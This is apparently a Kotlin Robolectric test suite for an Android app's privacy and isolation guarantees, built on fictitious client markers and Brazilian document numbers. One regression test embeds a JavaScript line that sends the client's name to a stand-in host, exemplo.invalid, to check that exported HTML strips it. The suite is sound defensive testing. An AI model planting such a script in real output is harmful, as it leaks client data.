package br.com.notefael.tradutorpj

import android.app.Application
import android.net.Uri
import android.webkit.WebResourceRequest
import java.io.ByteArrayInputStream
import java.io.File
import java.net.Proxy
import java.net.ProxySelector
import java.net.SocketAddress
import java.net.URI
import java.util.zip.ZipInputStream
import org.json.JSONObject
import org.junit.After
import org.junit.Assert.*
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.RuntimeEnvironment
import org.robolectric.annotation.Config

private const val CLIENTE = "CLIENTE-MARCADOR-QX7"
private const val OUTRO = "EMPRESA-MARCADOR-ZK9"
private const val SIGILO = "SIGILO-MARCADOR-RT4"
private const val INTERNO = "NOTA-INTERNA-MARCADOR"
private const val CPF = "123.456.789-09"
private const val CNPJ = "11.222.333/0001-81"
private const val CONTA = "conta 12345-6"
private val DIGITOS_PROIBIDOS = listOf(CPF, CNPJ, "12345-6", "12345678909", "11222333000181")

/**
 * M57 · Privacidade e isolamento ponta a ponta. Só dados fictícios; nenhum transporte real.
 * Testes `vazamento_` guardam vazamentos já corrigidos.
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34], application = Application::class)
class PrivacidadePontaAPontaTest {
    @get:Rule val pasta = TemporaryFolder()
    private var bib: Biblioteca? = null

    @After fun fechar() { bib?.db?.close() }

    // O Room recusa acesso na thread principal.
    private fun <T> noFundo(acao: (Biblioteca) -> T): T {
        val b = bib ?: Biblioteca(RuntimeEnvironment.getApplication()).also { bib = it }
        val executor = java.util.concurrent.Executors.newSingleThreadExecutor()
        try { return executor.submit(java.util.concurrent.Callable { acao(b) }).get() } finally { executor.shutdown() }
    }

    private fun semProibido(onde: String, texto: String, extras: List<String> = emptyList()) {
        (DIGITOS_PROIBIDOS + extras).forEach { assertFalse("$onde contém $it", texto.contains(it)) }
    }

    private fun recusa(acao: () -> Any?) = assertThrows(IllegalArgumentException::class.java) { acao() }

    private fun registro(explicacao: String = "Plano de estudo") = JSONObject()
        .put("valor", 1000).put("prazo", 10).put("taxa", 1).put("explicacao", explicacao).put("risco", "Sem garantia")
        .put("fonte", "Exemplo fictício").put("formula", "v/n").put("calculo", "1000/10")

    private fun ficha(
        id: String = "a", grupo: String = "g-$id", cliente: String = CLIENTE, aprovada: Boolean = true,
        dados: JSONObject = registro(), produto: String = "Consórcio",
    ) = Ficha(id, grupo, produto, cliente, 1, dados.toString(), 1_700_000_000_000, 2, 3, aprovada)

    private fun visual(html: String = "<p>ok</p>", css: String = "p{}", js: String = "var a=1;", recursos: JSONObject = JSONObject()) =
        registro().put("visual", JSONObject().put("html", html).put("css", css).put("js", js).put("recursos", recursos))

    private fun textoDoExcel(bytes: ByteArray): String {
        val saida = StringBuilder()
        ZipInputStream(ByteArrayInputStream(bytes)).use { zip ->
            while (zip.nextEntry != null) saida.appendLine(zip.readBytes().toString(Charsets.UTF_8))
        }
        return saida.toString()
    }

    /** Toda saída que o cliente pode receber de uma ficha, em texto. */
    private fun saidasDoCliente(f: Ficha): Map<String, String> {
        val material = prepararHtml(f, cenariosDePreparacao(f), VersaoMaterial.COMPLETA)
        return mapOf(
            "html" to htmlDoCliente(f),
            "pdf" to blocosDoPdf(f).joinToString("\n") { b -> "${b.rotulo}\n${b.valor}\n${b.barras.joinToString { it.legenda }}" },
            "excel" to textoDoExcel(gerarExcel(f)),
            "central" to material.html,
            "mensagem" to mensagemDeEnvio(material, TomMensagem.PROFISSIONAL),
            "nome" to (nomeArquivo(f.produto, f.cliente, f.versao, true) + " " + nomeExcel(f)),
        )
    }

    // ---- M57.1 · abrir aprovado offline ----

    private class EspiaoDeRede : ProxySelector() {
        val pedidos = mutableListOf<URI>()
        override fun select(uri: URI): List<Proxy> { pedidos += uri; return listOf(Proxy.NO_PROXY) }
        override fun connectFailed(uri: URI, sa: SocketAddress, e: java.io.IOException) = Unit
    }

    @Test fun m571_abrirAprovadoNaoFazPedidoDeRede() {
        val anterior = ProxySelector.getDefault()
        val espiao = EspiaoDeRede()
        ProxySelector.setDefault(espiao)
        try {
            val html = noFundo { b ->
                val f = ficha()
                b.salvar(f)
                (b.reabrir(f) as ReaberturaAcervo.Congelado).html
            }
            assertEquals(html, documentoDeAbertura(ReaberturaAcervo.Congelado(html)))
            assertTrue(html.contains("default-src 'none'"))
            assertFalse(Regex("""(?i)(?:src|href|action)\s*=\s*["']?(?:https?:)?//|url\(|@import""").containsMatchIn(html))
            assertTrue(espiao.pedidos.isEmpty())
        } finally { ProxySelector.setDefault(anterior) }
    }

    @Test fun m571_pacoteVisualTemCspSemConexao() {
        val html = htmlParaLeitor(ficha(dados = visual()))
        assertTrue(html.contains("default-src 'none'"))
        assertTrue(html.contains("form-action 'none'"))
        assertFalse(html.contains("connect-src"))
    }

    @Test fun m571_leitorBloqueiaRedeENavegacao() {
        assertTrue(leitorBloqueiaRede())
        val leitor = WebViewIsolada(RuntimeEnvironment.getApplication())
        try {
            assertTrue(leitor.settings.blockNetworkLoads)
            assertFalse(leitor.settings.allowFileAccess)
            assertFalse(leitor.settings.allowContentAccess)
            val pedido = object : WebResourceRequest {
                override fun getUrl(): Uri = Uri.parse("https://exemplo.invalid/?c=$CLIENTE")
                override fun isForMainFrame() = true
                override fun isRedirect() = false
                override fun hasGesture() = false
                override fun getMethod() = "GET"
                override fun getRequestHeaders() = emptyMap<String, String>()
            }
            val cliente = leitor.webViewClient
            assertTrue(cliente.shouldOverrideUrlLoading(leitor, pedido))
            assertEquals(0, cliente.shouldInterceptRequest(leitor, pedido)!!.data.readBytes().size)
        } finally { leitor.destroy() }
    }

    // ---- M57.2 · o que sairia: geração, reparo, índices, ajuste, troca de conta ----

    private val respostaValida =
        """{"valor":200000,"prazo":120,"taxa":16,"reserva":2,"lance":20,"explicacao":"Exemplo","risco":"Sem garantia","fonte":"Teste","formula":"v*(1+i+r)/n","calculo":"236000/120","resultado":1966.67}"""

    @Test fun m572_geracaoLimpaEnviaSoOPedido() {
        val enviados = mutableListOf<String>()
        solicitar("Consórcio para $CLIENTE", "Consórcio", "t", Ia { texto, _ -> enviados += texto; respostaValida }) { "BCB SGS 432" }
        assertEquals(1, enviados.size)
        // D9: nome de cliente pode ir na geração.
        assertTrue(enviados.single().contains(CLIENTE))
        semProibido("pedido à IA", enviados.single(), listOf(OUTRO, SIGILO))
    }

    @Test fun m572_reparoNaoDevolveConteudoDaResposta() {
        val enviados = mutableListOf<String>()
        val suja = JSONObject(respostaValida).put("explicacao", "Documento $CPF do $OUTRO").put("resultado", 1).toString()
        assertThrows(RascunhoBloqueado::class.java) {
            solicitar("Consórcio fictício", "Consórcio", "t", Ia { texto, _ -> enviados += texto; suja }) { "BCB SGS 432" }
        }
        assertTrue(enviados.size > 1)
        enviados.forEach { semProibido("reparo", it, listOf(OUTRO)) }
    }

    @Test fun m572_consultaDeIndicesSoLevaSerieEData() {
        val urls = mutableListOf<String>()
        indicesOficiais("Consórcio", "Selic e IPCA para $CLIENTE $CPF", ClienteSgs(TransporteSgs { url -> urls += url; "[]" }))
        assertTrue(urls.isNotEmpty())
        urls.forEach {
            assertTrue(it.startsWith("https://api.bcb.gov.br/"))
            semProibido("URL do SGS", it, listOf("MARCADOR"))
        }
    }

    @Test fun m572_ajusteLevaSoARevisaoDoAtendimento() {
        val repo = RepositorioMemoria()
        val conteudo = Conteudo("Texto fictício", listOf("Prazo fixo"), mapOf("taxa" to 1.0), emptyList())
        val h1 = Historico(repo, "g1")
        val r1 = h1.iniciar(conteudo)
        Historico(repo, "g2").iniciar(conteudo.copy(texto = "Plano do $OUTRO"))
        val contexto = h1.contextoDoAjuste(r1, Ajuste.SoLinguagem("Simplifique"))
        semProibido("ajuste", contexto, listOf(OUTRO))
    }

    @Test fun m572_trocaDeContaNaoCruzaSessoes() {
        val guardado = mutableMapOf<String, String>()
        val sessoes = Sessoes(object : ArmazenamentoSessao {
            override fun guardar(nome: String, token: String) { guardado[nome] = token }
            override fun ler(nome: String) = guardado[nome]
            override fun sair(nome: String) { guardado.remove(nome) }
        }) { 0L }
        for ((s, token) in listOf(Servico.CHATGPT to "token-gpt-1", Servico.GEMINI to "token-gemini")) {
            sessoes.concluir(s, sessoes.iniciar(s), token, 10_000L)
        }
        sessoes.desconectar(Servico.CHATGPT)
        assertNull(sessoes.tokenParaUso(Servico.CHATGPT))
        assertEquals("token-gemini", sessoes.tokenParaUso(Servico.GEMINI))
        sessoes.concluir(Servico.CHATGPT, sessoes.iniciar(Servico.CHATGPT), "token-gpt-2", 10_000L)
        assertEquals("token-gpt-2", sessoes.tokenParaUso(Servico.CHATGPT))
        assertFalse(guardado.values.contains("token-gpt-1"))
    }

    // ---- M57.2 · pesquisa ----

    @Test fun m572_pesquisaNaoLevaNomeNemDocumento() {
        val consultas = mutableListOf<String>()
        val busca = BuscaPublica { consultas += it; emptyList() }
        val pedido = "Qual a Selic para $CLIENTE e $OUTRO? Regras de consórcio para o $CLIENTE, valor 87654,32 em 2026."
        val extracao = extrairQuestoes(pedido, listOf(CLIENTE, OUTRO)) as Extracao.Questoes
        pesquisar(extracao, busca)
        assertTrue(consultas.isNotEmpty())
        consultas.forEach { semProibido("consulta pública", it, listOf("MARCADOR", "QX7", "ZK9", "CLIENTE", "87654")) }
    }

    // ---- M57.2 · segunda opinião ----

    private fun revisao(premissa: String = "Premissa do $CLIENTE") = Revisao(
        "rev1", "g1", 1, null,
        Conteudo("Texto sobre $CLIENTE $INTERNO", listOf(premissa), mapOf("taxa" to 1.5), listOf(Cenario("Plano $CLIENTE", mapOf("valor" to 1000.0)))),
    )

    @Test fun m572_segundaOpiniaoEnviaCopiaSemIdentidade() {
        val enviados = mutableListOf<String>()
        val proposta = proporRevisao(revisao(), GPT, listOf("v/n para $CLIENTE"), listOf("Planilha do $OUTRO"), listOf(CLIENTE, OUTRO))
        assertTrue(enviados.isEmpty())
        pedirParecer(proposta.autorizar(), Revisor { _, copia -> enviados += copia; RespostaRevisor("ok") })
        assertEquals(listOf(proposta.dados), enviados)
        assertEquals(GEM, proposta.provedor)
        semProibido("revisor", enviados.single(), listOf("MARCADOR", "QX7", "ZK9", CLIENTE, OUTRO, INTERNO))
    }

    // ---- M57.2 · envio de material ----

    private fun fonte(nomeArquivo: String, conteudo: String) = object : FonteAnexo {
        override val nome = nomeArquivo
        override val mime: String? = null
        override val tamanho: Long? = null
        override val origem = OrigemAnexo.ARQUIVOS
        override fun abrir() = ByteArrayInputStream(conteudo.toByteArray())
    }

    private fun anexos(atendimento: String) = AnexosAtendimento(
        atendimento, ArmazenamentoArquivos(File(pasta.root, "area")), LimitesAnexo(reservaLivre = 0),
    )

    private fun AnexosAtendimento.anexar(nome: String, conteudo: String) = processar(selecionar(listOf(fonte(nome, conteudo))).single().id)

    @Test fun m572_materialEnviadoSemNomeDeArquivo() {
        val area = anexos("g1")
        val a = area.anexar(
            "extrato-$CLIENTE.txt",
            "Arquivo extrato-$CLIENTE.txt\nFaturamento mensal ilustrativo\nCPF $CPF\nCNPJ $CNPJ\nDepósito na $CONTA",
        )
        val item = itemDeAnexo(a, (1..5).toSet())
        val envio = EnvioAtendimento("g1")
        val enviados = mutableListOf<String>()
        val previa = envio.previa(listOf(item), GPT, "rev1")
        envio.autorizar(previa)
        envio.enviar(listOf(item), GPT, "rev1", TransporteEnvio { _, c -> enviados += c })
        assertEquals(listOf(previa.conteudo), enviados)
        assertFalse(enviados.single().contains("extrato-"))
        assertTrue(enviados.single().contains("Faturamento"))
        // A autorização vale uma vez.
        recusa { envio.enviar(listOf(item), GPT, "rev1", TransporteEnvio { _, c -> enviados += c }) }
        assertEquals(1, enviados.size)
    }

    @Test fun m572_confidencialNaoSai() {
        val restrito = Material("m1", "g1", "Contrato $CLIENTE", "c", "o", "Cláusula ilustrativa", null, false)
        val envio = EnvioAtendimento("g1")
        val casos = listOf(
            itemDeMaterial(restrito, BaseConhecimento(porAtendimento = mapOf("g1" to listOf(restrito))).consultar(SessaoConhecimento("g1"), "cláusula").trechos),
        )
        var chamadas = 0
        for (item in casos) {
            val previa = envio.previa(listOf(item), GPT, "rev1")
            assertFalse(previa.podeAutorizar)
            assertEquals("", previa.conteudo)
            recusa { envio.autorizar(previa) }
            recusa { envio.enviar(listOf(item), GPT, "rev1", TransporteEnvio { _, _ -> chamadas++ }) }
        }
        assertEquals(0, chamadas)
    }

    // ---- M57.2 · regras ----

    @Test fun m572_regrasNaoGuardamNemLevamCliente() {
        recusa { EstadoRegras().memorizar("Sempre citar $CLIENTE", Destino.global, listOf(CLIENTE)) }
        var estado = EstadoRegras()
        repeat(CORRECOES_PARA_SUGERIR) { estado = estado.registrarCorrecao("Citar $CLIENTE", "Consórcio", listOf(CLIENTE)) }
        assertTrue(estado.correcoes.isEmpty())
        estado = estado.memorizar("Use frases curtas", Destino.global).memorizar("Compare com o plano da $OUTRO", Destino.conversa("g2"))
        assertFalse(estado.textoParaPedido("Consórcio", "g1", listOf(CLIENTE)).contains(OUTRO))
        assertFalse(estado.paraJson().contains(OUTRO))
        // Regra antiga com nome que virou identidade deixa de ser enviada.
        val antiga = EstadoRegras().memorizar("Citar a $OUTRO", Destino.global)
        assertEquals("", antiga.textoParaPedido("Consórcio", "g1", listOf(OUTRO)))
    }

    // ---- M57.3 · saídas ----

    @Test fun m573_saidasDoClienteSemMarcadorProibidoNemCampoInterno() {
        val dados = registro().put("comentarioInterno", INTERNO).put("observacoes", "$INTERNO $OUTRO").put("pedidoOriginal", SIGILO)
        saidasDoCliente(ficha(dados = dados)).forEach { (onde, texto) -> semProibido(onde, texto, listOf(INTERNO, OUTRO, SIGILO)) }
    }

    @Test fun m573_rascunhoNuncaExporta() {
        val r = ficha(aprovada = false)
        recusa { htmlDoCliente(r) }
        recusa { blocosDoPdf(r) }
        recusa { gerarExcel(r) }
        recusa { cenariosDePreparacao(r) }
        recusa { prepararHtml(r, cenariosDePreparacao(ficha()), VersaoMaterial.COMPLETA) }
        recusa { exportarPortavel(AcervoLocal(listOf(r))) }
        assertFalse(acervoParaJson(listOf(r)).contains(CLIENTE))
        assertFalse(entraEmApresentacao(r.aprovada))
        assertFalse(podeExportarOuApresentar(false, "Exportar"))
        val exportado = noFundo { b -> b.dao.gravar(r); b.exportar() }
        assertFalse(exportado.contains(CLIENTE))
    }

    // ---- M57.4 · isolamento, temporário, revogação, restrito ----

    @Test fun m574_saidasDeUmAtendimentoNaoCitamOutro() {
        val a = ficha("a", "g1", CLIENTE)
        val b = ficha("b", "g2", OUTRO, dados = registro("Explicação exclusiva $SIGILO"))
        saidasDoCliente(a).forEach { (onde, texto) -> semProibido(onde, texto, listOf(OUTRO, SIGILO)) }
        saidasDoCliente(b).forEach { (onde, texto) -> semProibido(onde, texto, listOf(CLIENTE)) }
        val material = prepararHtml(a, cenariosDePreparacao(a), VersaoMaterial.COMPLETA)
        assertTrue(impedimentosDoMaterial(material, a, material.html, listOf(OUTRO)).isEmpty())
        val cita = ficha("c", "g3", CLIENTE, dados = registro("Como fizemos para a $OUTRO"))
        val sujo = prepararHtml(cita, cenariosDePreparacao(cita), VersaoMaterial.COMPLETA)
        assertTrue(impedimentosDoMaterial(sujo, cita, sujo.html, listOf(OUTRO)).contains("O material cita outro cliente."))
    }

    @Test fun m574_anexosNaoAtravessamAtendimento() {
        val um = anexos("g1")
        val dois = anexos("g2")
        val a = um.anexar("um.txt", "Conteúdo ilustrativo do $CLIENTE")
        var chamadas = 0
        recusa { dois.item(a.id) }
        recusa { dois.autorizar(a, GPT) }
        recusa { dois.enviar(listOf(a.id), GPT) { chamadas++ } }
        recusa { EnvioAtendimento("g2").previa(listOf(itemDeAnexo(a, setOf(1))), GPT, "r") }
        recusa { BaseConhecimento().cadastrarAnexo(SessaoConhecimento("g2"), a, "c", autorizado = true) }
        // Revogação: remover o anexo derruba a autorização.
        um.autorizar(a, GPT)
        um.remover(a.id)
        recusa { um.enviar(listOf(a.id), GPT) { chamadas++ } }
        val envio = EnvioAtendimento("g1")
        val item = ItemEnvio("x", "g1", TipoAnexo.TEXTO, listOf("ilustrativo"))
        envio.autorizar(envio.previa(listOf(item), GPT, "r"))
        envio.recusar()
        recusa { envio.enviar(listOf(item), GPT, "r", TransporteEnvio { _, _ -> chamadas++ }) }
        assertEquals(0, chamadas)
    }

    private fun BaseConhecimento.com(sessao: SessaoConhecimento, id: String, texto: String) =
        (cadastrar(sessao, MaterialNovo("Nota $id", "Geral", "Cadastro", texto, autorizado = true), id = id) as ResultadoCadastro.Aceito).base

    @Test fun m574_conhecimentoSeparadoTemporarioERevogado() {
        val g1 = SessaoConhecimento("g1")
        val g2 = SessaoConhecimento("g2")
        val temp = SessaoConhecimento("g3", temporaria = true)
        var base = BaseConhecimento().com(g1, "m1", "garantia do $CLIENTE").com(temp, "m3", "garantia do $SIGILO")
        base = (base.memorizar(g1, "garantia preferida", fontes = listOf("m1"), id = "mem1") as ResultadoMemoria.Gravada).base

        val doOutro = base.consultar(g2, "garantia")
        assertTrue(doOutro.trechos.isEmpty())
        assertTrue(doOutro.memoriasUsadas.isEmpty())
        recusa { base.removerFonte(g2, "m1") }
        assertFalse(base.consultar(g1, "garantia").trechos.any { it.texto.contains(SIGILO) })

        assertFalse(base.persistencia(temp).usaMemorias)
        assertTrue(base.memorizar(temp, "garantia") is ResultadoMemoria.Recusada)
        assertFalse(base.paraJson().contains(SIGILO))
        assertFalse(base.encerrar(temp).materiais(temp).any { it.texto.contains(SIGILO) })

        val revogada = base.removerFonte(g1, "m1")
        val depois = revogada.consultar(g1, "garantia")
        assertTrue(depois.trechos.isEmpty())
        assertTrue(depois.memoriasUsadas.isEmpty())
        assertFalse(revogada.paraJson().contains(CLIENTE))
    }

    private val colecaoRestrita = EstadoColecoes(listOf(Colecao("c1", "Sigilosos", setOf("gr"), restrita = true)))

    @Test fun m574_pacotePortavelDeixaRestritoTemporarioERascunhoDeFora() {
        val local = AcervoLocal(
            listOf(
                ficha("a", "ga"), ficha("r", "gr", SIGILO), ficha("t", "gt", OUTRO), ficha("d", "gd", INTERNO, aprovada = false),
            ),
            colecaoRestrita, setOf("ga", "gr", "gt"),
        )
        val pacote = exportarPortavel(local, gruposTemporarios = setOf("gt"))
        assertEquals(1, pacote.restritas)
        semProibido("backup portátil", pacote.texto, listOf(SIGILO, OUTRO, INTERNO, "Sigilosos"))
        assertTrue(sugestoesGerais(local.fichas, colecaoRestrita, "Consórcio").none { it.grupo == "gr" })
    }

    // ---- Logs e backup do sistema (inspeção estática) ----

    @Test fun m573_semLogNoCodigoESemBackupDoSistema() {
        val fontes = File("src/main/java").walkTopDown().filter { it.extension == "kt" }.toList()
        assertTrue(fontes.isNotEmpty())
        val log = Regex("""\bLog\.[vdiwe]\b|\bprintln\(|printStackTrace|android\.util\.Log""")
        assertEquals(emptyList<String>(), fontes.filter { log.containsMatchIn(it.readText()) }.map { it.name })
        assertTrue(File("src/main/AndroidManifest.xml").readText().contains("android:allowBackup=\"false\""))
    }

    @Test fun m573_toStringDeObjetosSensiveisNaoLevaConteudo() {
        val anexo = anexos("g1").anexar("$CLIENTE.txt", "Texto $SIGILO")
        val material = Material("m", "g1", CLIENTE, "c", "o", SIGILO, null, false)
        val item = itemDeAnexo(anexo, setOf(1))
        listOf(anexo, anexo.estado, material, item, MemoriaLocal("x", "g1", SIGILO), EnvioAtendimento("g1").previa(listOf(item), GPT, "r"))
            .forEach { semProibido("toString", it.toString(), listOf(CLIENTE, SIGILO)) }
    }

    // ---- Regressão dos vazamentos corrigidos ----

    @Test fun vazamento_exportarBibliotecaLevaDocumentoRestrito() {
        val texto = noFundo { b ->
            b.dao.gravar(ficha("r", "gr", SIGILO))
            b.dao.definir(Preferencia(CHAVE_COLECOES, gravarColecoes(colecaoRestrita)))
            b.exportar()
        }
        assertFalse(texto.contains(SIGILO))
    }

    private fun htmlSeSair(dados: JSONObject) = runCatching { htmlDoCliente(ficha(dados = dados)) }.getOrDefault("")

    @Test fun vazamento_htmlExportadoNavegaParaForaPeloJs() {
        val dados = visual(js = "location.href='https://exemplo.invalid/?c='+encodeURIComponent(d.cliente);")
        assertFalse(htmlSeSair(dados).contains("exemplo.invalid"))
    }
}
